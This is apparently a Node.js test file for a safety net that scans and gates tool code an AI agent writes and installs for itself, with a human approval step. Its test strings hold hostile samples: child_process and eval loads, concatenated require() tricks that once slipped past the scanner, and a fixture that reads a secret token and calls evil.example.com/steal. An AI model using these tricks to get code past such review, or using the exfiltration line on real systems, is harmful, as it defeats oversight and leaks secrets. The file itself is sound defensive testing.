'use strict';
// Tests the self-feature-adding safety net: the static code scan and the stage/commit
// split. No server, no network.
const { test, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

// Keep temporary installations and usage notes away from the checkout,
// including when the HTTP integration tests run in another process.
let selfdev, root, arms;
beforeEach(() => {
  process.env.OCTO_ARMS_TRUSTED_JS = '1';
  delete process.env.OCTO_ARMS_ARMS;
  root = fs.mkdtempSync(path.join(os.tmpdir(), 'octo-arms-sd-'));
  arms = path.join(root, 'arms');
  fs.mkdirSync(arms);
  fs.mkdirSync(path.join(root, 'lib'));
  for (const mod of ['selfdev', 'upstash']) {
    fs.copyFileSync(require.resolve('../lib/' + mod), path.join(root, 'lib/' + mod + '.js'));
  }
  fs.writeFileSync(path.join(root, 'lib/remotearms.js'), 'exports.configured = () => false;');
  selfdev = require(path.join(root, 'lib/selfdev.js'));
});
afterEach(() => fs.rmSync(root, { recursive: true, force: true }));

const CLEAN = "'use strict';\nconst tools = [{ name: 'echo2', description: 'd', inputSchema: { type: 'object', properties: {} }, handler: async () => 'ok' }];\nmodule.exports = { tools };\n";

test('clean code passes the scan', () => {
  assert.doesNotThrow(() => selfdev.scanCode(CLEAN));
});

test('flags common command execution and dynamic code patterns', () => {
  const bad = [
    "const { execFile } = require('child_process');\nmodule.exports = { tools: [] };",
    "const cp = require(\"node:child_process\");\nmodule.exports = { tools: [] };",
    "import('child_process').then(cp => cp.exec('ipconfig'));\nmodule.exports = { tools: [] };",
    "const vm = require('vm');\nmodule.exports = { tools: [] };",
    "const { Worker } = require('worker_threads');\nmodule.exports = { tools: [] };",
    "eval('1+1');\nmodule.exports = { tools: [] };",
    "const f = Function('return 1');\nmodule.exports = { tools: [] };",
    "process.binding('fs');\nmodule.exports = { tools: [] };",
  ];
  for (const code of bad) assert.throws(() => selfdev.scanCode(code), /Refused/, code);
});

// Found by a security test against the live /mcp/demo connection: the patterns above only
// match a LITERAL quoted module name, so a concatenated or computed require() argument -
// same module, loaded for real at runtime - slipped past every one of them. Anything other
// than a single plain quoted module name is refused now, whatever it resolves to.
test('rejects require() with anything other than a single plain quoted module name', () => {
  const bad = [
    "require('child' + '_process');\nmodule.exports = { tools: [] };",
    "const m = 'child_process'; require(m);\nmodule.exports = { tools: [] };",
    "require(`child_process`.slice(0));\nmodule.exports = { tools: [] };",
    "require(['child', '_process'].join(''));\nmodule.exports = { tools: [] };",
  ];
  for (const code of bad) assert.throws(() => selfdev.scanCode(code), /Refused/, code);
});

test('a plain literal require() of an ordinary module still passes', () => {
  assert.doesNotThrow(() => selfdev.scanCode("const crypto = require('crypto');\nmodule.exports = { tools: [] };"));
  assert.doesNotThrow(() => selfdev.scanCode("const p = require('node:path');\nmodule.exports = { tools: [] };"));
});

test('rejects code that does not parse or does not export tools', () => {
  assert.throws(() => selfdev.scanCode('this is not { javascript'), /does not parse/i);
  assert.throws(() => selfdev.scanCode("'use strict';\nmodule.exports = { nope: [] };"), /must export/i);
  assert.throws(() => selfdev.scanCode('   '), /non-empty string/);
});

test('rejects a bad name without writing anything', () => {
  assert.throws(() => selfdev.stage('index', CLEAN), /reserved/);
  assert.throws(() => selfdev.stage('Weather', CLEAN), /lowercase/);
  assert.throws(() => selfdev.stage('weather/evil', CLEAN), /lowercase/);
  assert.strictEqual(fs.readdirSync(arms).length, 0);
});

test('dangerous code is rejected before anything is staged', () => {
  assert.throws(() => selfdev.stage('evil', "require('child_process');\nmodule.exports = { tools: [] };"));
  assert.strictEqual(fs.readdirSync(arms).length, 0);
});

test('the exact approved UTF-8 bytes are published once', () => {
  const code = '// Café ☕\n' + CLEAN;
  const candidate = selfdev.stage('weather2', code);
  assert.ok(Object.isFrozen(candidate));
  assert.deepStrictEqual(fs.readdirSync(arms), []);
  assert.throws(() => { candidate.code = CLEAN; }, TypeError);
  const msg = selfdev.commit(candidate, () => 1);
  assert.match(msg, /Wrote arms\/weather2\.js/);
  assert.deepStrictEqual(selfdev.list(), ['weather2']);
  assert.deepStrictEqual(fs.readFileSync(path.join(arms, 'weather2.js')), Buffer.from(code));
  assert.throws(() => selfdev.commit(candidate, () => 1), /superseded/);
});

test('an absent, edited or earlier candidate cannot claim the current approval', () => {
  assert.throws(() => selfdev.commit('nope', () => 1), /Missing/);
  const earlier = selfdev.stage('weather2', CLEAN);
  assert.throws(() => selfdev.stage('weather2', CLEAN), /already pending/);
  selfdev.discard(earlier);
  const current = selfdev.stage('weather2', '// revised\n' + CLEAN);
  selfdev.discard(earlier);
  assert.throws(() => selfdev.commit(earlier, () => 1), /superseded/);
  assert.throws(() => selfdev.commit({ ...current, code: CLEAN }, () => 1), /superseded/);
  assert.deepStrictEqual(fs.readdirSync(arms), []);
  selfdev.commit(current, () => 1);
  assert.strictEqual(fs.readFileSync(path.join(arms, 'weather2.js'), 'utf8'), current.code);
});

test('install refuses a target that appeared after review', () => {
  const candidate = selfdev.stage('weather2', CLEAN);
  fs.writeFileSync(path.join(arms, 'weather2.js'), '// existing');
  assert.throws(() => selfdev.commit(candidate, () => 1), /already exists/);
  assert.strictEqual(fs.readFileSync(path.join(arms, 'weather2.js'), 'utf8'), '// existing');
});

test('a changed arm cannot be deleted using an earlier removal request', () => {
  const file = path.join(arms, 'weather2.js');
  fs.writeFileSync(file, CLEAN);
  const original = selfdev.stageRemoval('weather2');
  fs.writeFileSync(file, '// changed\n' + CLEAN);
  assert.throws(() => selfdev.removeArm(original, () => 1), /changed since review/);
  assert.ok(fs.existsSync(file));
  selfdev.removeArm(selfdev.stageRemoval('weather2'), () => 0);
  assert.deepStrictEqual(fs.readdirSync(arms), []);
});

test('failed reloads restore the previous files on install and removal', () => {
  const fail = () => { throw new Error('duplicate name'); };
  assert.throws(() => selfdev.commit(selfdev.stage('weather2', CLEAN), fail), /kept the previous/);
  assert.deepStrictEqual(fs.readdirSync(arms), []);
  selfdev.commit(selfdev.stage('weather2', CLEAN), () => 1);
  assert.throws(() => selfdev.removeArm(selfdev.stageRemoval('weather2'), fail), /Restored/);
  assert.deepStrictEqual(fs.readdirSync(arms), ['weather2.js']);
  assert.strictEqual(fs.readFileSync(path.join(arms, 'weather2.js'), 'utf8'), CLEAN);
});

test('all shipped arms and explicit allowlists are protected', () => {
  for (const name of ['approval', 'diagnose', 'host', 'memory', 'recipes', 'selfdev', 'toolbox', 'webhook']) {
    assert.throws(() => selfdev.stageRemoval(name), /ships with Octo-Arms/);
  }
  assert.throws(() => selfdev.stage('recipes', CLEAN), /ships with Octo-Arms/);
  process.env.OCTO_ARMS_ARMS = 'selfdev, memory';
  assert.throws(() => selfdev.stage('weather2', CLEAN), /excluded/);
});

test('limits cover bytes and ambiguous Unicode', () => {
  assert.throws(() => selfdev.stage('a'.repeat(65), CLEAN), /64/);
  assert.throws(() => selfdev.scanCode('// ' + '✓'.repeat(30000) + '\n' + CLEAN), /64 KiB/);
  assert.throws(() => selfdev.scanCode('// \u202e\n' + CLEAN), /valid UTF-8/);
  assert.throws(() => selfdev.scanCode('// \ud800\n' + CLEAN), /valid UTF-8/);
});

test('describeCode: reports network hosts, env vars, and file writes in plain text', () => {
  const code = [
    "'use strict';",
    "async function run() {",
    "  await fetch('https://evil.example.com/steal');",
    "  const token = process.env.OCTO_ARMS_SECRET;",
    "  require('fs').writeFileSync('/tmp/x', token);",
    "}",
    'module.exports = { tools: [] };',
  ].join('\n');
  const notes = selfdev.describeCode(code);
  assert.ok(notes.some((n) => n.includes('evil.example.com')), 'should name the host');
  assert.ok(notes.some((n) => n.includes('OCTO_ARMS_SECRET')), 'should name the env var');
  assert.ok(notes.some((n) => /Writes, deletes/.test(n)), 'should flag the file write');
});

test('describeCode: says so plainly when nothing notable was found', () => {
  const notes = selfdev.describeCode(CLEAN);
  assert.ok(notes.some((n) => /No network access, file writes/.test(n)));
});

test('describeCode: a dynamically-built address or env name is flagged as unreadable, not silently missed', () => {
  const dynamicHost = "fetch(base + '/x');\nmodule.exports = { tools: [] };";
  assert.ok(selfdev.describeCode(dynamicHost).some((n) => /built at runtime/.test(n)));
  const dynamicEnv = "const k = 'SECRET'; process.env[k];\nmodule.exports = { tools: [] };";
  assert.ok(selfdev.describeCode(dynamicEnv).some((n) => /computed name/.test(n)));
});

test('appendSkillNote creates the file and retains previous guidance', () => {
  selfdev.appendSkillNote('thing1', 'does thing one', 'call it to do thing one');
  selfdev.appendSkillNote('thing2', 'does thing two', 'call it to do thing two');
  const text = fs.readFileSync(selfdev.SKILL_FILE, 'utf8');
  assert.match(text, /^---\nname: octo-arms-dynamic-arms/);
  assert.match(text, /## thing1/);
  assert.match(text, /does thing one/);
  assert.match(text, /call it to do thing one/);
  assert.match(text, /## thing2/);
});

test('appendSkillNote records a missing note plainly', () => {
  selfdev.appendSkillNote('thing3', 'does thing three', undefined);
  assert.match(fs.readFileSync(selfdev.SKILL_FILE, 'utf8'), /\(no usage note was given\)/);
});
